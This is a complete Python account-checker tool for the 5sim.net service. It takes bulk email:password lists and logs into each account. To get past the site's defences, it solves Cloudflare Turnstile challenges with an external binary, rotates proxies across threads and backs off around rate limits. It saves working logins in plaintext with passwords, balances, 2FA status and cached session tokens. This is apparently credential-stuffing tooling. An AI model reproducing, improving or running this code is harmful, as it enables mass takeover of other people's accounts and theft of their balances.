#!/usr/bin/env python3
"""5sim account checker: email:pass in, live accounts + balance out."""

import argparse
import json
import os
import random
import re
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

from .client import FiveSimClient
from .constants import TOKEN_CACHE
from .env import load_dotenv, env_str, env_int, env_float, env_bool
from .errors import (
    FiveSimError,
    LoginError,
    ProfileError,
    RateLimitError,
    TurnstileError,
)
from .log_utils import log, set_log_context
from .proxy_utils import normalize_proxy_url, proxy_label

_EMAIL_SHAPE = re.compile(r'^[^@\s]+@[^@\s]+\.[A-Za-z0-9-]{2,}$')


# ------------------------------------------------------------ session cache

def load_session_cache(cache_path=None):
    path = cache_path or TOKEN_CACHE
    try:
        with open(path, 'r', encoding='utf-8-sig') as f:
            data = json.load(f)
        return data if isinstance(data, dict) else {}
    except Exception:
        return {}


def write_session_cache(cache, cache_path=None):
    path = cache_path or TOKEN_CACHE
    try:
        parent = os.path.dirname(os.path.abspath(path))
        if parent:
            os.makedirs(parent, exist_ok=True)
        tmp = path + '.tmp'
        with open(tmp, 'w', encoding='utf-8') as f:
            json.dump(cache or {}, f, indent=2)
            f.flush()
            try:
                os.fsync(f.fileno())
            except OSError:
                pass
        os.replace(tmp, path)
        return True
    except Exception as e:
        log(f"[!] Could not write session cache: {e}")
        return False


# ------------------------------------------------------------------ checker

class FiveSimChecker:
    """Check 5sim accounts programmatically or from a file.

    Each account is logged in through 5sim's web API:
    CSRF -> cfsolve Turnstile -> POST /v1/guest/auth/login ->
    GET /v1/user/profile. Successful logins are cached (JWT + cookies) so a
    later run can re-check the profile without solving Turnstile again.
    """

    def __init__(self, credentials_file=None, threads=1, proxy=None,
                 proxy_file=None, credentials=None, output_file=None,
                 on_result=None, cfsolve_path=None, turnstile_wait=40,
                 cfsolve_timeout=120, timeout=30, delay=0.0,
                 rate_limit_wait=60, max_retries=2, token_cache=None,
                 use_cache=True, limit=None, cache_only=False, api_key=None):
        self.credentials_file = credentials_file
        self.credentials = credentials
        self.threads = threads
        self.proxy = proxy
        self.proxy_file = proxy_file
        self.output_file = output_file
        self.on_result = on_result
        self.cfsolve_path = cfsolve_path
        self.turnstile_wait = turnstile_wait
        self.cfsolve_timeout = cfsolve_timeout
        self.timeout = timeout
        self.delay = delay
        self.rate_limit_wait = rate_limit_wait
        self.max_retries = max_retries
        self.token_cache_path = token_cache or TOKEN_CACHE
        self.use_cache = use_cache
        self.limit = limit
        self.cache_only = cache_only
        self.api_key = (str(api_key).strip() if api_key else '') or None

        self.lock = threading.Lock()
        self.results = []
        self.working = 0
        self.failed = 0
        self.skipped = 0
        self.proxies = []
        self._session_cache = load_session_cache(self.token_cache_path)
        self._gate_until = 0.0
        self._gate_streak = 0
        self._thread_state = threading.local()
        self._next_slot = 0

    # ---------------------------------------------------------------- input

    @staticmethod
    def _parse_credential(item):
        if isinstance(item, dict):
            email = str(item.get('email') or item.get('username') or '')
            password = str(item.get('password') or item.get('pass') or '')
            return email.strip(), password.strip()
        if isinstance(item, (tuple, list)) and len(item) >= 2:
            return str(item[0]).strip(), str(item[1]).strip()
        if isinstance(item, str):
            line = item.strip().lstrip('\ufeff')
            if ':' in line:
                email, password = line.split(':', 1)
                return email.strip(), password.strip()
        return '', ''

    def load_credentials(self):
        accounts = []
        seen = set()
        malformed = 0
        not_email = 0
        dupes = 0

        def add(email, password):
            nonlocal malformed, not_email, dupes
            email, password = email.strip(), password.strip()
            if not email or not password:
                malformed += 1
                return
            if not _EMAIL_SHAPE.match(email):
                not_email += 1
                return
            key = (email.lower(), password)
            if key in seen:
                dupes += 1
                return
            seen.add(key)
            accounts.append((email, password))

        if self.credentials is not None:
            items = self.credentials
            if isinstance(items, str):
                items = items.splitlines()
            for item in items:
                add(*self._parse_credential(item))
        else:
            if not self.credentials_file:
                raise ValueError("credentials_file or credentials is required")
            try:
                with open(self.credentials_file, 'r', encoding='utf-8-sig',
                          errors='ignore') as f:
                    raw_text = f.read()
            except FileNotFoundError:
                raise FileNotFoundError(
                    f"File '{self.credentials_file}' not found.")

            stripped = raw_text.lstrip()
            json_items = None
            if stripped.startswith('{') or stripped.startswith('['):
                try:
                    data = json.loads(raw_text)
                    if isinstance(data, dict):
                        data = data.get('accounts') or []
                    if isinstance(data, list):
                        json_items = data
                except ValueError:
                    json_items = None

            if json_items is not None:
                for item in json_items:
                    add(*self._parse_credential(item))
            else:
                for line in raw_text.splitlines():
                    line = line.strip().lstrip('\ufeff')
                    if not line:
                        continue
                    if ':' not in line:
                        malformed += 1
                        continue
                    email, password = line.split(':', 1)
                    add(email, password)

        if malformed:
            log(f"[*] Skipped {malformed} malformed line(s)")
        if not_email:
            log(f"[*] Skipped {not_email} line(s) that are not email addresses")
        if dupes:
            log(f"[*] Skipped {dupes} duplicate account(s)")
        if not accounts:
            raise ValueError("No valid email:pass lines found.")
        return accounts

    def load_proxies(self):
        if self.proxy:
            return [normalize_proxy_url(self.proxy)]
        if self.proxy_file:
            proxies = []
            try:
                with open(self.proxy_file, 'r', encoding='utf-8-sig',
                          errors='ignore') as f:
                    for line in f:
                        line = line.strip().lstrip('\ufeff')
                        if line and not line.startswith('#'):
                            proxies.append(normalize_proxy_url(line))
            except FileNotFoundError:
                raise FileNotFoundError(
                    f"Proxy file '{self.proxy_file}' not found.")
            if not proxies:
                raise ValueError("No proxies found in proxy file.")
            return proxies
        return []

    # --------------------------------------------------------- rate limiting

    def _wait_for_gate(self):
        while True:
            with self.lock:
                until = self._gate_until
            now = time.time()
            if until <= now:
                return True
            wait = min(until, now + 300) - now + random.uniform(0.5, 2.0)
            log(f"  [GATE] 5sim rate limited - waiting {wait:.0f}s...")
            time.sleep(wait)

    def _record_rate_limit(self, retry_after=None):
        with self.lock:
            self._gate_streak += 1
            base = float(self.rate_limit_wait or 60)
            if retry_after:
                try:
                    base = max(base, float(retry_after))
                except (TypeError, ValueError):
                    pass
            backoff = min(base * (2 ** min(self._gate_streak - 1, 3)), 600)
            self._gate_until = max(self._gate_until, time.time() + backoff)
            log(f"  [GATE] 5sim rate limit - backing off {backoff:.0f}s "
                f"(streak {self._gate_streak})")

    def _clear_rate_limit(self):
        with self.lock:
            self._gate_streak = 0

    # -------------------------------------------------------------- checking

    def _make_client(self, proxy=None, cached=None):
        session = None
        if cached is not None:
            session = __import__('requests').Session()
        client = FiveSimClient(
            proxy=proxy, cfsolve_path=self.cfsolve_path,
            timeout=self.timeout, turnstile_wait=self.turnstile_wait,
            cfsolve_timeout=self.cfsolve_timeout, session=session,
            api_key=self.api_key)
        if cached is not None:
            client.restore_session(cached.get('token'),
                                    cached.get('cookies') or {})
        return client

    def _cached_session(self, email):
        if self.api_key or not self.use_cache:
            return None
        entry = self._session_cache.get(email.lower())
        if isinstance(entry, dict) and entry.get('token') and entry.get('cookies'):
            return entry
        return None

    def _save_session(self, email, client):
        if self.api_key or not self.use_cache:
            return
        exported = client.export_session()
        entry = {
            'token': exported.get('token'),
            'cookies': exported.get('cookies') or {},
            'updated_at': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        }
        with self.lock:
            self._session_cache[email.lower()] = entry
            write_session_cache(self._session_cache, self.token_cache_path)

    def _drop_cached_session(self, email):
        with self.lock:
            if email.lower() in self._session_cache:
                self._session_cache.pop(email.lower(), None)
                write_session_cache(self._session_cache, self.token_cache_path)

    def _fill_working(self, result, profile, client, source):
        result.update({
            'ok': True,
            'status': 'working',
            'user_id': profile.get('id'),
            'balance': profile.get('balance'),
            'frozen_balance': profile.get('frozen_balance'),
            'rating': profile.get('rating'),
            'total_active_orders': profile.get('total_active_orders'),
            'did_order': profile.get('did_order'),
            'is_totp': profile.get('is_totp'),
            'default_country': profile.get('default_country'),
            'default_operator': profile.get('default_operator'),
            'last_order': profile.get('last_order'),
            'last_top_orders': profile.get('last_top_orders'),
            'last_top_idx': profile.get('last_top_idx'),
            'account': profile,
            'token': client.jwt,
            'source': source,
            'error': None,
        })
        return result

    def _fail(self, result, status, error, status_code=None, code=None):
        result['ok'] = False
        result['status'] = status
        result['error'] = error
        result['http_status'] = status_code
        result['code'] = code
        return result

    def check_account(self, email, password, proxy=None):
        """Check one 5sim account and return a result dict."""
        started = time.time()
        email = (email or '').strip()
        result = {
            'email': email, 'password': password, 'ok': False,
            'status': 'login_failed', 'user_id': None, 'balance': None,
            'frozen_balance': None, 'rating': None,
            'total_active_orders': None, 'did_order': None,
            'is_totp': None, 'default_country': None,
            'default_operator': None, 'last_order': None,
            'last_top_orders': None, 'last_top_idx': None,
            'account': None, 'token': None,
            'source': None, 'error': None, 'http_status': None,
            'code': None, 'elapsed': 0.0,
        }

        # 0) API key mode: no login / Turnstile / cache needed
        if self.api_key:
            self._wait_for_gate()
            client = self._make_client(proxy)
            try:
                profile = client.profile()
            except RateLimitError as e:
                self._record_rate_limit(e.retry_after)
                self._fail(result, 'rate_limited', str(e), e.status,
                            'rate_limited')
            except ProfileError as e:
                if e.status in (401, 403):
                    self._fail(result, 'invalid_api_key', str(e), e.status,
                                'invalid_api_key')
                else:
                    self._fail(result, 'profile_failed', str(e), e.status,
                                'profile_failed')
            except Exception as e:
                self._fail(result, 'error', f'{type(e).__name__}: {e}')
            else:
                result['email'] = profile.get('email') or email or 'api-key'
                self._clear_rate_limit()
                self._fill_working(result, profile, client, 'api_key')
            result['elapsed'] = round(time.time() - started, 2)
            return result

        # 1) try cached session first
        cached = self._cached_session(email)
        if cached:
            client = self._make_client(proxy, cached=cached)
            try:
                profile = client.profile()
                log(f"  [CACHE] {email}: reused cached session")
                self._fill_working(result, profile, client, 'cache')
                result['elapsed'] = round(time.time() - started, 2)
                return result
            except RateLimitError as e:
                self._record_rate_limit(e.retry_after)
                self._fail(result, 'rate_limited', str(e), e.status, 'rate_limited')
                result['elapsed'] = round(time.time() - started, 2)
                return result
            except FiveSimError as e:
                log(f"  [CACHE] {email}: cached session invalid "
                    f"({type(e).__name__}: {str(e)[:120]}), logging in again")
                self._drop_cached_session(email)
            except Exception as e:
                log(f"  [CACHE] {email}: cached session error ({type(e).__name__}), "
                    f"logging in again")
                self._drop_cached_session(email)

        # 2) fresh login
        self._wait_for_gate()
        client = self._make_client(proxy)
        try:
            client.login(email, password)
        except RateLimitError as e:
            self._record_rate_limit(e.retry_after)
            self._fail(result, 'rate_limited', str(e), e.status, 'rate_limited')
            result['elapsed'] = round(time.time() - started, 2)
            return result
        except LoginError as e:
            if e.invalid_credentials:
                self._fail(result, 'invalid_credentials', str(e), e.status, e.code)
            elif e.turnstile_failed:
                self._fail(result, 'turnstile_failed', str(e), e.status, e.code)
            elif e.rate_limited:
                self._record_rate_limit()
                self._fail(result, 'rate_limited', str(e), e.status, e.code)
            else:
                self._fail(result, 'login_failed', str(e), e.status, e.code)
            result['elapsed'] = round(time.time() - started, 2)
            return result
        except TurnstileError as e:
            self._fail(result, 'turnstile_failed', str(e), None, 'turnstile_error')
            result['elapsed'] = round(time.time() - started, 2)
            return result
        except Exception as e:
            self._fail(result, 'error', f'{type(e).__name__}: {e}')
            result['elapsed'] = round(time.time() - started, 2)
            return result

        try:
            profile = client.profile()
        except RateLimitError as e:
            self._record_rate_limit(e.retry_after)
            self._fail(result, 'rate_limited', str(e), e.status, 'rate_limited')
            result['elapsed'] = round(time.time() - started, 2)
            return result
        except ProfileError as e:
            self._fail(result, 'profile_failed', str(e), e.status, 'profile_failed')
            result['elapsed'] = round(time.time() - started, 2)
            return result
        except Exception as e:
            self._fail(result, 'error', f'{type(e).__name__}: {e}')
            result['elapsed'] = round(time.time() - started, 2)
            return result

        self._clear_rate_limit()
        self._save_session(email, client)
        self._fill_working(result, profile, client, 'login')
        result['elapsed'] = round(time.time() - started, 2)
        return result

    # -------------------------------------------------------- orchestration

    def _slot_index(self):
        state = self._thread_state
        slot = getattr(state, 'slot', None)
        if slot is None:
            with self.lock:
                slot = self._next_slot
                self._next_slot += 1
            state.slot = slot
        return slot

    def _proxy_for_slot(self, slot):
        with self.lock:
            proxies = list(self.proxies)
        if not proxies:
            return None
        return proxies[slot % len(proxies)]

    def check_account_thread(self, index, total, email, password):
        slot = self._slot_index()
        set_log_context(f"T{slot + 1} {index}/{total} {email}")
        if index > 1 and self.delay and self.delay > 0:
            time.sleep(random.uniform(self.delay * 0.7, self.delay * 1.3))
        proxy = self._proxy_for_slot(slot)
        if proxy:
            log(f"  [PROXY] {email} -> {proxy_label(proxy)}")

        result = self.check_account(email, password, proxy=proxy)
        attempt = 0
        while (result['status'] == 'rate_limited'
               and attempt < self.max_retries):
            attempt += 1
            log(f"  [RETRY] {email}: rate limit cleared? retry "
                f"{attempt}/{self.max_retries}")
            self._wait_for_gate()
            result = self.check_account(email, password, proxy=proxy)

        with self.lock:
            if result['ok']:
                self.working += 1
                log(f"[+] [{index}/{total}] {email} : WORKING "
                    f"(balance={result.get('balance')}, "
                    f"rating={result.get('rating')}, "
                    f"orders={result.get('total_active_orders')}, "
                    f"source={result.get('source')}) "
                    f"in {result['elapsed']:.1f}s")
                self.save_account_immediately(result)
            else:
                self.failed += 1
                err = f" | {str(result.get('error'))[:200]}" if result.get('error') else ''
                log(f"[-] [{index}/{total}] {email} : FAILED "
                    f"({result['status']}) in {result['elapsed']:.1f}s{err}")
            self.results.append(result)

        if self.on_result is not None:
            try:
                self.on_result(result)
            except Exception as e:
                log(f"  [ERROR] on_result callback failed: {e}")

    def _resolve_output_file(self):
        if self.output_file is False:
            return None
        if self.output_file:
            return os.path.abspath(self.output_file)
        if self.credentials_file:
            source_dir = os.path.dirname(os.path.abspath(self.credentials_file))
            base_filename = os.path.basename(self.credentials_file)
            return os.path.join(source_dir, f"live-{base_filename}")
        return None

    def check_accounts(self):
        set_log_context('main')
        if (self.api_key and self.credentials is None
                and not self.credentials_file):
            # API key identifies one account; no credentials file needed.
            accounts = [('api-key', '')]
        else:
            accounts = self.load_credentials()
        if self.cache_only:
            before = len(accounts)
            accounts = [a for a in accounts if self._cached_session(a[0])]
            log(f"[*] Cache-only mode: {len(accounts)} of {before} "
                f"account(s) have a cached session")
        if self.limit is not None and self.limit >= 0:
            accounts = accounts[:self.limit]
        self.proxies = self.load_proxies()
        total = len(accounts)
        if total == 0:
            log("[!] No accounts to check")
            return []
        self.working = 0
        self.failed = 0
        self.results = []

        self.output_file = self._resolve_output_file()
        if self.output_file:
            try:
                with open(self.output_file, 'w', encoding='utf-8') as f:
                    f.write(f"5sim Working Accounts - {self.output_file}\n")
                    f.write("=" * 60 + "\n\n")
            except Exception as e:
                log(f"[!] Error creating output file: {e}")

        log('')
        log(f"[*] Checking {total} 5sim account(s)...")
        log(f"[*] Threads: {self.threads}")
        if self.api_key:
            log("[*] Auth: 5sim API key (Turnstile login skipped)")
        else:
            log(f"[*] Session cache: {self.use_cache} "
                f"({self.token_cache_path})")
        if self.proxies:
            log(f"[*] Proxies: {len(self.proxies)} (assigned per worker)")
        else:
            log("[*] Proxies: none (direct connection)")
        if self.output_file:
            log(f"[*] Working accounts will be saved to: {self.output_file}")
        else:
            log("[*] Output file: disabled (results returned programmatically)")
        log('')

        try:
            with ThreadPoolExecutor(max_workers=self.threads) as executor:
                futures = []
                for i, (email, password) in enumerate(accounts, 1):
                    futures.append(executor.submit(
                        self.check_account_thread, i, total, email, password))
                for future in as_completed(futures):
                    try:
                        future.result()
                    except Exception as e:
                        log(f"  [ERROR] Thread error: {e}")
        finally:
            self.close()

        log('')
        log('=' * 50)
        log("Summary:")
        log(f"  Total:   {total}")
        log(f"  Working: {self.working}")
        log(f"  Failed:  {self.failed}")
        log(f"  Success rate: {self.working / total * 100:.2f}%")
        if self.output_file:
            log(f"  Output file: {self.output_file}")
        log('=' * 50)
        log('')
        return self.results

    def save_account_immediately(self, result):
        if not self.output_file:
            return
        country = result.get('default_country') or {}
        operator = result.get('default_operator') or {}
        c_name = (country.get('name') or '').strip()
        c_iso = (country.get('iso') or '').strip()
        c_prefix = (country.get('prefix') or '').strip()
        op_name = (operator.get('name') or '').strip()
        country_line = (f"Default Country: {c_name} ({c_iso}, {c_prefix})"
                         if (c_name or c_iso or c_prefix) else "Default Country: -")
        operator_line = f"Default Operator: {op_name or '-'}"
        try:
            with open(self.output_file, 'a', encoding='utf-8') as f:
                f.write(f"Email: {result['email']}\n")
                f.write(f"Password: {result['password']}\n")
                f.write(f"User ID: {result.get('user_id')}\n")
                f.write(f"Balance: {result.get('balance')}\n")
                f.write(f"Frozen Balance: {result.get('frozen_balance')}\n")
                f.write(f"Rating: {result.get('rating')}\n")
                f.write(f"Active Orders: {result.get('total_active_orders')}\n")
                f.write(f"Did Order: {result.get('did_order')}\n")
                f.write(f"2FA (TOTP): {result.get('is_totp')}\n")
                f.write(country_line + "\n")
                f.write(operator_line + "\n")
                f.write(f"Last Order: {result.get('last_order') or '-'}\n")
                if result.get('last_top_orders'):
                    f.write(f"Last Top Orders: {result.get('last_top_orders')}\n")
                f.write(f"Session Source: {result.get('source')}\n")
                f.write(f"Checked At: "
                        f"{time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}\n")
                f.write("-" * 60 + "\n\n")
        except Exception as e:
            log(f"[!] Error saving account to file: {e}")

    def close(self):
        pass

    def __enter__(self):
        return self

    def __exit__(self, exc_type, exc, tb):
        self.close()
        return False


# ------------------------------------------------------------- module API

def check_accounts(accounts, *, threads=1, proxy=None, proxy_file=None,
                    output_file=False, on_result=None, cfsolve_path=None,
                    turnstile_wait=40, cfsolve_timeout=120, timeout=30,
                    delay=0.0, rate_limit_wait=60, max_retries=2,
                    token_cache=None, use_cache=True, limit=None,
                    cache_only=False, api_key=None):
    """Check several 5sim accounts and return a list of result dicts.

    ``accounts`` may be an ``email:pass`` text file path, a JSON file with
    accounts, or an iterable of strings / (email, password) pairs / dicts.
    With ``cache_only=True`` only accounts with a cached session are checked
    (no Turnstile solve for uncached ones).
    """
    if isinstance(accounts, (str, os.PathLike)):
        credentials_file = str(accounts)
        credentials = None
    else:
        credentials_file = None
        credentials = accounts
    checker = FiveSimChecker(
        credentials_file=credentials_file, threads=threads, proxy=proxy,
        proxy_file=proxy_file, credentials=credentials,
        output_file=output_file, on_result=on_result,
        cfsolve_path=cfsolve_path, turnstile_wait=turnstile_wait,
        cfsolve_timeout=cfsolve_timeout, timeout=timeout, delay=delay,
        rate_limit_wait=rate_limit_wait, max_retries=max_retries,
        token_cache=token_cache, use_cache=use_cache, limit=limit,
        cache_only=cache_only, api_key=api_key)
    return checker.check_accounts()


def check_account(email, password, *, proxy=None, cfsolve_path=None,
                   turnstile_wait=40, cfsolve_timeout=120, timeout=30,
                   on_result=None, token_cache=None, use_cache=True,
                   api_key=None):
    """Check one 5sim account and return its result dict."""
    results = check_accounts(
        [(email, password)], threads=1, proxy=proxy, output_file=False,
        on_result=on_result, cfsolve_path=cfsolve_path,
        turnstile_wait=turnstile_wait, cfsolve_timeout=cfsolve_timeout,
        timeout=timeout, token_cache=token_cache, use_cache=use_cache,
        api_key=api_key)
    if results:
        return results[0]
    return {'email': email, 'password': password, 'ok': False,
            'status': 'login_failed', 'account': None, 'elapsed': 0.0}


def main(argv=None):
    load_dotenv()
    parser = argparse.ArgumentParser(
        description='Check 5sim.net accounts from an email:pass file.')
    parser.add_argument('credentials_file', nargs='?', default=None,
                        help='text file, one email:pass per line, or JSON '
                             'accounts file (default: FIVESIM_ACCOUNTS_FILE '
                             'from .env)')
    parser.add_argument('--threads', type=int,
                        default=env_int('FIVESIM_THREADS', 1),
                        help='number of parallel checks (default: 1)')
    parser.add_argument('--proxy', default=env_str('FIVESIM_PROXY'),
                        help='single proxy URL, e.g. http://user:pass@host:port')
    parser.add_argument('--proxy-file', default=env_str('FIVESIM_PROXY_FILE'),
                        help='text file with one proxy URL per line')
    parser.add_argument('--output', default=env_str('FIVESIM_CHECK_OUTPUT'),
                        help='output file (default: live-<input filename> next '
                             'to the input file)')
    parser.add_argument('--cfsolve-path', default=env_str('FIVESIM_CFSOLVE_PATH'),
                        help='path to the cfsolve cf-solve binary '
                             '(default: bin/cf-solve.exe)')
    parser.add_argument('--turnstile-wait', type=int,
                        default=env_int('FIVESIM_TURNSTILE_WAIT', 40),
                        help='--wait seconds passed to cfsolve (default: 40)')
    parser.add_argument('--cfsolve-timeout', type=int,
                        default=env_int('FIVESIM_CFSOLVE_TIMEOUT', 120),
                        help='hard timeout for one cfsolve run (default: 120)')
    parser.add_argument('--timeout', type=int,
                        default=env_int('FIVESIM_HTTP_TIMEOUT', 30),
                        help='HTTP request timeout in seconds (default: 30)')
    parser.add_argument('--delay', type=float,
                        default=env_float('FIVESIM_DELAY', 0.0),
                        help='extra jittered delay between accounts '
                             '(default: 0)')
    parser.add_argument('--rate-limit-wait', type=int,
                        default=env_int('FIVESIM_RATE_LIMIT_WAIT', 60),
                        help='base backoff seconds on HTTP 429 (default: 60)')
    parser.add_argument('--max-retries', type=int,
                        default=env_int('FIVESIM_MAX_RETRIES', 2),
                        help='retries per account after a rate limit '
                             '(default: 2)')
    parser.add_argument('--token-cache',
                        default=env_str('FIVESIM_TOKEN_CACHE', TOKEN_CACHE),
                        help='session cache JSON file')
    parser.add_argument('--no-cache', dest='use_cache',
                        action='store_false', default=env_bool('FIVESIM_USE_CACHE', True),
                        help='ignore cached sessions and always log in')
    parser.add_argument('--limit', type=int,
                        default=env_int('FIVESIM_LIMIT', None),
                        help='check only the first N valid accounts')
    parser.add_argument('--cache-only', action='store_true',
                        default=env_bool('FIVESIM_CACHE_ONLY', False),
                        help='only check accounts that have a cached session '
                             '(never solves Turnstile for uncached ones)')
    parser.add_argument(
        '--api-key', default=env_str('FIVESIM_API_KEY'),
        help='5sim API key (skips Turnstile; uses the API key for all '
             'accounts in this run, or set FIVESIM_API_KEY)')
    args = parser.parse_args(argv)

    credentials_file = args.credentials_file or env_str(
        'FIVESIM_ACCOUNTS_FILE')
    if not credentials_file and not args.api_key:
        log("[!] credentials_file is required (argument or "
            "FIVESIM_ACCOUNTS_FILE in .env), unless --api-key / "
            "FIVESIM_API_KEY is set")
        sys.exit(1)
    if args.threads < 1 or args.threads > 10:
        log("Thread count must be between 1 and 10")
        sys.exit(1)

    checker = FiveSimChecker(
        credentials_file, threads=args.threads, proxy=args.proxy,
        proxy_file=args.proxy_file,
        output_file=args.output if args.output else None,
        cfsolve_path=args.cfsolve_path,
        turnstile_wait=args.turnstile_wait,
        cfsolve_timeout=args.cfsolve_timeout, timeout=args.timeout,
        delay=args.delay, rate_limit_wait=args.rate_limit_wait,
        max_retries=args.max_retries, token_cache=args.token_cache,
        use_cache=args.use_cache, limit=args.limit,
        cache_only=args.cache_only, api_key=args.api_key)
    try:
        checker.check_accounts()
    except (FileNotFoundError, ValueError, RuntimeError) as e:
        log(f"[!] {e}")
        sys.exit(1)


if __name__ == '__main__':
    main()
